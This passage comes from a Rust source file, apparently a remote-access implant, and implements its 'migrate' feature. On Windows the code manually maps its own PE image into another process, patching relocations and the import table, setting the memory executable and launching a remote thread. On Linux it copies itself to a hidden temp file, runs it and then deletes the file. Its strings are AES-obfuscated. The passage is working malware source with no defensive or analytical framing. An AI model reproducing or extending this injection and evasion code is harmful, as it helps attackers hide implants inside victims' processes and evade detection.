                    let num_entries = (block_sz - 8) / 2;
                    for j in 0..num_entries {
                        let entry_off = offset + 8 + j * 2;
                        if entry_off + 2 > image_copy.len() { break; }
                        let entry = rd_u16(&image_copy, entry_off)?;
                        let reloc_type = (entry >> 12) & 0xF;
                        let reloc_offset = (entry & 0xFFF) as usize;

                        if reloc_type == 10 { // IMAGE_REL_BASED_DIR64
                            let addr = page_rva + reloc_offset;
                            if addr + 8 <= image_copy.len() {
                                let val = rd_u64(&image_copy, addr)?;
                                let new_val = (val as i64 + delta) as u64;
                                image_copy[addr..addr+8].copy_from_slice(&new_val.to_le_bytes());
                            }
                        }
                    }
                    offset += block_sz;
                }
            }
        }

        // Resolve Import Address Table (IAT).
        // Without this, import thunks remain as raw RVAs and every call to an
        // external API (kernel32, ntdll, etc.) jumps to an invalid address,
        // instantly crashing the target process.
        //
        // System DLLs (kernel32, ntdll, etc.) are mapped at the same virtual
        // address in all processes, so we can resolve addresses in OUR process
        // and write them into the remote image.
        let import_rva = rd_u32(pe_bytes, oh+120)? as usize;
        let import_size = rd_u32(pe_bytes, oh+124)? as usize;
        if import_rva != 0 && import_size != 0 {
            // Each import descriptor is 20 bytes
            let mut desc_off = import_rva;
            loop {
                if desc_off + 20 > image_copy.len() { break; }
                let name_rva = rd_u32(&image_copy, desc_off+12)? as usize;
                if name_rva == 0 { break; } // null terminator

                let olt_rva = rd_u32(&image_copy, desc_off)? as usize;
                let iat_rva = rd_u32(&image_copy, desc_off+16)? as usize;
                let lookup_rva = if olt_rva != 0 { olt_rva } else { iat_rva };

                // Read DLL name from image
                if name_rva < image_copy.len() {
                    let name_end = image_copy[name_rva..].iter().position(|&b| b == 0).unwrap_or(0) + name_rva;
                    let dll_name = std::ffi::CString::new(&image_copy[name_rva..name_end])
                        .unwrap_or_default();
                    let h_dll = LoadLibraryA(dll_name.as_ptr());

                    if !h_dll.is_null() {
                        let mut thunk_off = 0usize;
                        loop {
                            if lookup_rva + thunk_off + 8 > image_copy.len() { break; }
                            let thunk = rd_u64(&image_copy, lookup_rva + thunk_off)?;
                            if thunk == 0 { break; }

                            let func_addr = if thunk & (1u64 << 63) != 0 {
                                // Import by ordinal
                                GetProcAddress(h_dll, (thunk & 0xFFFF) as usize as *const i8)
                            } else {
                                // Import by name (skip 2-byte hint)
                                let hint_rva = thunk as usize + 2;
                                if hint_rva < image_copy.len() {
                                    let fn_end = image_copy[hint_rva..].iter().position(|&b| b == 0).unwrap_or(0) + hint_rva;
                                    let fn_name = std::ffi::CString::new(&image_copy[hint_rva..fn_end])
                                        .unwrap_or_default();
                                    GetProcAddress(h_dll, fn_name.as_ptr())
                                } else { ptr::null_mut() }
                            };

                            // Write resolved address into IAT
                            let iat_slot = iat_rva + thunk_off;
                            if iat_slot + 8 <= image_copy.len() {
                                let addr_val = func_addr as u64;
                                image_copy[iat_slot..iat_slot+8].copy_from_slice(&addr_val.to_le_bytes());
                            }
                            thunk_off += 8;
                        }
                    }
                }
                desc_off += 20;
            }
        }

        // Write the fully patched image (relocations + IAT) back
        WriteProcessMemory(h_process, remote_base, image_copy.as_ptr() as *const c_void,
            size_of_image, &mut written);

        // Set memory to executable
        let mut old = 0u32;
        VirtualProtectEx(h_process, remote_base, size_of_image, ffi.page_execute_readwrite, &mut old);

        // Create remote thread at entry point
        let entry = (remote_base as usize + entry_rva) as *const c_void;
        let h_thread = CreateRemoteThread(h_process, ptr::null_mut(), 0, entry, remote_base, 0, ptr::null_mut());
        if h_thread.is_null() {
            return Err(format!("{}: {}", aes_str!("CreateRemoteThread failed"), GetLastError()));
        }
        CloseHandle(h_thread);

        Ok(())
    }
}

// ── Linux Implementation ───────────────────────────────────────────────

#[cfg(target_os = "linux")]
pub mod linux {
    use super::*;
    use std::os::unix::fs::PermissionsExt;
    use std::process::Command;

    fn random_temp_name(prefix: &str, ext: &str) -> String {
        use rand::RngCore;
        let mut buf = [0u8; 16];
        rand::rngs::OsRng.fill_bytes(&mut buf);
        format!("{}{}.{}", prefix, hex::encode(buf), ext)
    }

    /// On Linux, migration is simpler: fork+exec from a temp copy,
    /// or inject via ptrace (already in injection/linux.rs).
    /// Here we do the fork+exec approach since it's more reliable.
    pub fn spawn_migrate(pe_bytes: &[u8]) -> Result<String, String> {
        let temp_dir = std::env::temp_dir();
        let temp_name = random_temp_name(&aes_str!("."), &aes_str!("dll"));
        let temp_path = temp_dir.join(&temp_name);

        fs::write(&temp_path, pe_bytes).map_err(|e| format!("{}: {}", aes_str!("Write"), e))?;
        fs::set_permissions(&temp_path, fs::Permissions::from_mode(0o755))
            .map_err(|e| format!("{}: {}", aes_str!("Chmod"), e))?;

        let child = Command::new(&temp_path)
            .spawn()
            .map_err(|e| format!("{}: {}", aes_str!("Spawn"), e))?;

        let pid = child.id();
        let path_display = temp_path.display().to_string();

        // Schedule cleanup of the temp file (the new process has it open)
        std::thread::spawn(move || {
            std::thread::sleep(std::time::Duration::from_secs(3));
            let _ = fs::remove_file(&temp_path);
        });

        Ok(format!("{} {} ({})", aes_str!("Migrated to PID"), pid, path_display))
    }
}

// ── Cross-platform dispatch ────────────────────────────────────────────

/// Spawn a new process and migrate the agent into it.
/// On success, the caller should exit the current process.
pub fn migrate_spawn(binary_path: &str) -> Result<String, String> {
    let pe_bytes = read_self()?;

    #[cfg(target_os = "windows")]
    unsafe { return windows::spawn_migrate(binary_path, &pe_bytes); }

    #[cfg(target_os = "linux")]
    { let _ = binary_path; return linux::spawn_migrate(&pe_bytes); }

    #[cfg(not(any(target_os = "windows", target_os = "linux")))]
    Err(aes_str!("Migration not supported on this OS"))
}

/// Inject the agent into an existing process by PID.
/// On success, the caller should exit the current process.
pub fn migrate_inject(pid: u32) -> Result<String, String> {
    let pe_bytes = read_self()?;

    #[cfg(target_os = "windows")]
    unsafe { return windows::inject_migrate(pid, &pe_bytes); }

    #[cfg(not(target_os = "windows"))]
    {
        let _ = pid;
        let _ = pe_bytes;
        Err(aes_str!("PID migration requires Windows (use migrate:spawn on Linux)"))
    }
}

#[cfg(test)]
mod tests {

    // Pin the zero-resolve guard convention: resolve_ptr returns 0 when
    // an export cannot be resolved; every wrapper in this file bails with
    // a type-appropriate failure value instead of transmuting+calling
    // address 0 (instant AV).
    #[test]
    fn guard_zero_resolve_convention() {
        use crate::agent::injection::win_resolve::unresolved;
        assert!(unresolved(0), "zero pointer is the only unresolved sentinel");
        assert!(!unresolved(1));
        assert!(!unresolved(usize::MAX));

        // WaitForSingleObject guards to WAIT_FAILED (0xFFFFFFFF), never
        // WAIT_OBJECT_0 (0), and ResumeThread guards to (DWORD)-1.
        assert_eq!(u32::MAX, 0xFFFF_FFFF);
        assert_ne!(u32::MAX, 0u32); // 0 == WAIT_OBJECT_0
    }
}
